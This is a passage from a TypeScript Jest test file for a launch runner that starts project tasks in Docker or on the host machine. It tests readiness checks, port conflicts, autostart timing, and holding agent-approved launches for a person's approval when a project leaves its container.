                worktreePaths: () => Promise.resolve([]),
                environmentOf: (projectId) => (projectId === 'p1' ? environment : null),
                describedIn: () => Promise.resolve(DESCRIBED_ON_MACHINE)
            }
        });
    });

    test('has its service asked for where it was started, also once its project moved', async () => {
        runner = placed();
        await storeOfTwo.save('p1', 0, [server]);
        await runner.start('p1', 'run-server', { actor: 'person' });
        await flush();
        environment = null;
        listening.add(8000);
        timers.advance(PROBE_INTERVAL_MS);
        await until(() => runner.list()[0]?.state === 'running');

        expect(asked).toEqual(['p1 docker/container', 'p1 docker/container']);
    });

    test('shares no port with a launch on another network, and does with one on its own', async () => {
        runner = placed();
        await storeOfTwo.save('p1', 0, [server]);
        await storeOfTwo.approveTogether('p2', (all) => all);
        await runner.start('p1', 'run-server', { actor: 'person' });

        expect(await runner.start('p2', 'run-server', { actor: 'person' })).toEqual({ outcome: 'started' });
        expect(await runner.stop('p2', 'run-server', { force: true })).toBe(1);
        await until(() => runner.running('p2') === 0);
        expect(await runner.stop('p1', 'run-server', { force: true })).toBe(1);
        await until(() => runner.running('p1') === 0);

        // The environment shares the network of this machine now.
        place = { network: 'machine' };
        await runner.start('p1', 'run-server', { actor: 'person' });
        expect(await runner.start('p2', 'run-server', { actor: 'person' })).toEqual({
            outcome: 'busy',
            busy: { projectId: 'p1', launchId: 'run-server', port: 8000 }
        });
    });

    test('starts nothing while that is not ready, and says why', async () => {
        place = NOT_READY;
        runner = placed();
        await storeOfTwo.save('p1', 0, [server]);

        await expect(runner.start('p1', 'run-server', { actor: 'person' })).rejects.toMatchObject({
            code: 'environment-not-ready',
            message: 'Docker is not ready'
        });
        const [resolved] = await storeOfTwo.resolveAll('p1');
        await expect(runner.startIn(resolved!, folder)).rejects.toMatchObject({ code: 'environment-not-ready' });
        // A folder nobody can look up now is no reason of its own, or the task would count as failed.
        await expect(runner.startIn({ ...resolved!, cwd: join(root, 'elsewhere') }, folder)).rejects.toMatchObject({ code: 'environment-not-ready' });
        expect(adapter.spawned).toHaveLength(0);
    });

    test('starts what starts with it once that is ready, once', async () => {
        place = NOT_READY;
        runner = placed();
        await storeOfTwo.save('p1', 0, [{ ...tests, autostart: true }]);
        await runner.opened('p1');
        // News that brings nothing leaves it waiting.
        await runner.placeMoved(projectKey('p1'));
        expect(adapter.spawned).toHaveLength(0);

        place = { network: 'net:[42]' };
        await runner.placeMoved(projectKey('p2'));
        expect(adapter.spawned).toHaveLength(0);
        await runner.placeMoved(projectKey('p1'));
        ptyOf('run-tests').exit(0);
        await until(() => runner.running('p1') === 0);
        await runner.placeMoved(projectKey('p1'));
        expect(adapter.spawned.map((pty) => pty.options.args.at(-1))).toEqual([tests.command]);
    });

    test('starts it once when the environment is ready while that is asked', async () => {
        runner = runnerWith({
            store: storeOfTwo,
            placeOf: async () => {
                if (place !== NOT_READY) {
                    return place;
                }
                place = { network: 'net:[42]' };
                moved = runner.placeMoved(projectKey('p1'));

                return NOT_READY;
            }
        });
        let moved = Promise.resolve();
        place = NOT_READY;
        await storeOfTwo.save('p1', 0, [{ ...tests, autostart: true }]);
        await runner.opened('p1');
        await moved;

        expect(adapter.spawned).toHaveLength(1);
    });

    test('runs a quick task once when that news and the answer say the same', async () => {
        let moved: Promise<void> | null = null;
        runner = runnerWith({
            store: storeOfTwo,
            placeOf: async () => {
                if (moved === null) {
                    moved = runner.placeMoved(projectKey('p1'));
                } else if (adapter.spawned.length > 0) {
                    ptyOf('run-tests').exit(0);
                    await until(() => runner.running('p1') === 0);
                }

                return place;
            }
        });
        await storeOfTwo.save('p1', 0, [{ ...tests, autostart: true }]);
        await runner.opened('p1');
        await moved;

        expect(adapter.spawned).toHaveLength(1);
    });

    test('goes on with what starts with it when the environment stopped halfway', async () => {
        let away = true;
        runner = runnerWith({
            store: storeOfTwo,
            placeOf: async () => place,
            // The folder is looked up inside, which is gone by now.
            checkCwd: async (_folder, cwd) => {
                if (away) {
                    throw new ToolRefusal('environment-not-ready', 'Docker is not ready');
                }

                return cwd;
            }
        });
        await storeOfTwo.save('p1', 0, [{ ...tests, autostart: true }]);
        await runner.opened('p1');
        expect(adapter.spawned).toHaveLength(0);

        away = false;
        await runner.placeMoved(projectKey('p1'));
        expect(adapter.spawned).toHaveLength(1);
    });

    /* Sessions of which those of `failing` do not start, as in an environment that stopped after it was last asked about. */
    function failingSessions(failing: (exec: string) => boolean): LaunchSessions {
        const sessions = managerSessions(manager, () => Promise.resolve(null));

        return {
            ...sessions,
            create: async (options) => {
                if (failing(options.exec)) {
                    throw new SessionError('spawn-failed', 'the variables could not be written');
                }
                await sessions.create(options);
            }
        };
    }

    test('starts the rest once it is back when it stopped halfway, and never again what it started before', async () => {
        let away = true;
        const lint: LaunchConfigEntry = { id: 'lint', name: 'Lint', kind: 'task', command: 'bun lint', shared: false };
        const both: LaunchConfigEntry = { id: 'both', name: 'Both', kind: 'group', launches: ['run-tests', 'lint'], shared: false };
        const seed: LaunchConfigEntry = { id: 'seed', name: 'Seed', kind: 'task', command: 'bun run seed', shared: false };
        runner = runnerWith({
            store: storeOfTwo,
            placeOf: async (_projectId, anew) => (anew && away ? NOT_READY : { network: 'net:[42]' }),
            sessions: failingSessions((exec) => away && exec === lint.command)
        });
        await storeOfTwo.save('p1', 0, [{ ...seed, autostart: true }, tests, lint, { ...both, autostart: true }]);
        await runner.opened('p1');
        expect(adapter.spawned.map((pty) => pty.options.args.at(-1))).toEqual([seed.command, tests.command]);
        ptyOf('seed').exit(0);
        ptyOf('run-tests').exit(0);
        await until(() => runner.running('p1') === 0);

        away = false;
        await runner.placeMoved(projectKey('p1'));
        expect(adapter.spawned.map((pty) => pty.options.args.at(-1))).toEqual([seed.command, tests.command, lint.command]);
    });

    test('goes on after a launch that failed for a reason of its own, which it does not try again', async () => {
        let away = false;
        const tried: (string | undefined)[] = [];
        const broken: LaunchConfigEntry = { id: 'broken', name: 'Broken', kind: 'task', command: 'bun broken', shared: false, autostart: true };
        runner = runnerWith({
            store: storeOfTwo,
            placeOf: async (_projectId, anew) => (anew && away ? NOT_READY : { network: 'net:[42]' }),
            sessions: failingSessions((exec) => {
                tried.push(exec);
                away = exec === tests.command && tried.length === 2;

                return away || exec === broken.command;
            })
        });
        await storeOfTwo.save('p1', 0, [broken, { ...tests, autostart: true }]);
        await runner.opened('p1');
        expect(adapter.spawned).toHaveLength(0);

        await runner.placeMoved(projectKey('p1'));
        expect(tried).toEqual([broken.command, tests.command, tests.command]);
        expect(adapter.spawned).toHaveLength(1);
    });

    test('says that it is not ready when a terminal fails to start in one that stopped unseen, and what failed when it is', async () => {
        let away = true;
        runner = runnerWith({
            store: storeOfTwo,
            placeOf: async (_projectId, anew) => (anew && away ? NOT_READY : { network: 'net:[42]' }),
            sessions: failingSessions(() => true)
        });
        await storeOfTwo.save('p1', 0, [server]);

        await expect(runner.start('p1', 'run-server', { actor: 'person' })).rejects.toMatchObject({
            code: 'environment-not-ready',
            message: 'Docker is not ready'
        });
        away = false;
        await expect(runner.start('p1', 'run-server', { actor: 'person' })).rejects.toMatchObject({ code: 'spawn-failed' });
        expect(runner.list()).toEqual([]);
    });

    test('asks a person about what an agent approved inside once the project runs on the machine, and starts nothing by itself', async () => {
        const held: HeldStart[] = [];
        const { shared: _shared, ...launch } = tests;
        place = NOT_READY;
        runner = runnerWith({
            store: storeOfTwo,
            placeOf: async () => place,
            holds: { held: (start) => (held.push(start), 'card-1'), answeredByStart: () => null, ended: () => undefined }
        });
        await storeOfTwo.saveByAgent('p1', launch, false, { approve: true, expected: null, ranIn: 'docker/container' });
        expect((await storeOfTwo.read('p1')).approved).toEqual(['run-tests']);
        // A process inside writes the file itself, and whether a launch starts with its project is no part of the approval.
        await editLaunchOnDisk(fake, folder, 'private', (entry) => {
            entry.autostart = true;
        });
        expect((await storeOfTwo.read('p1')).approved).toEqual(['run-tests']);
        await runner.opened('p1');
        expect(held).toEqual([]);

        environment = null;
        place = { network: 'machine' };
        await runner.placeMoved(projectKey('p1'));

        expect(adapter.spawned).toHaveLength(0);
        expect(held.map(({ launchId, members }) => [launchId, members[0]!.approved])).toEqual([['run-tests', false]]);
    });

    test('starts nothing on the machine for a project that leaves its environment while a start is under way', async () => {
        const held: string[] = [];
        runner = runnerWith({
            store: storeOfTwo,
            holds: { held: ({ launchId }) => (held.push(launchId), 'card-1'), answeredByStart: () => null, ended: () => undefined },
            placeOf: async () => place,
            sessions: {
                ...failingSessions(() => false),
                // The news comes while the terminal is placed, which then refuses it.
                create: async () => {
                    environment = null;
                    place = { network: 'machine' };
                    await runner.placeMoved(projectKey('p1'));
                    throw new SessionError('spawn-failed', 'This project runs somewhere else than where this was approved.');
                }
            }
        });
        await storeOfTwo.save('p1', 0, [{ ...tests, autostart: true }]);
        await runner.opened('p1');

        expect(held).toEqual(['run-tests']);
        expect(adapter.spawned).toHaveLength(0);
    });

    test('refuses a start whose project moved between the look at its approval and the start', async () => {
        await storeOfTwo.save('p1', 0, [{ ...tests, cwd: '.' }]);
        const [approved] = await storeOfTwo.resolveAll('p1');
        runner = placed();
        environment = null;

        await expect(runner.startIn(approved!, folder)).rejects.toMatchObject({ code: 'environment-not-ready' });
        expect(adapter.spawned).toHaveLength(0);
    });

    test('starts nothing for a project that closed while it waited', async () => {
        place = NOT_READY;
        runner = placed();
        await storeOfTwo.save('p1', 0, [{ ...tests, autostart: true }]);
        await runner.opened('p1');
        await runner.end('p1');

        place = { network: 'net:[42]' };
        await runner.placeMoved(projectKey('p1'));
        expect(adapter.spawned).toHaveLength(0);
    });

    test('says nothing of an environment when nothing starts with the project', async () => {
        const placeOf = jest.fn(async () => NOT_READY);
        runner = runnerWith({ placeOf });
        await store.save('p1', 0, [tests]);
        await runner.opened('p1');

        expect(placeOf).not.toHaveBeenCalled();
    });
});
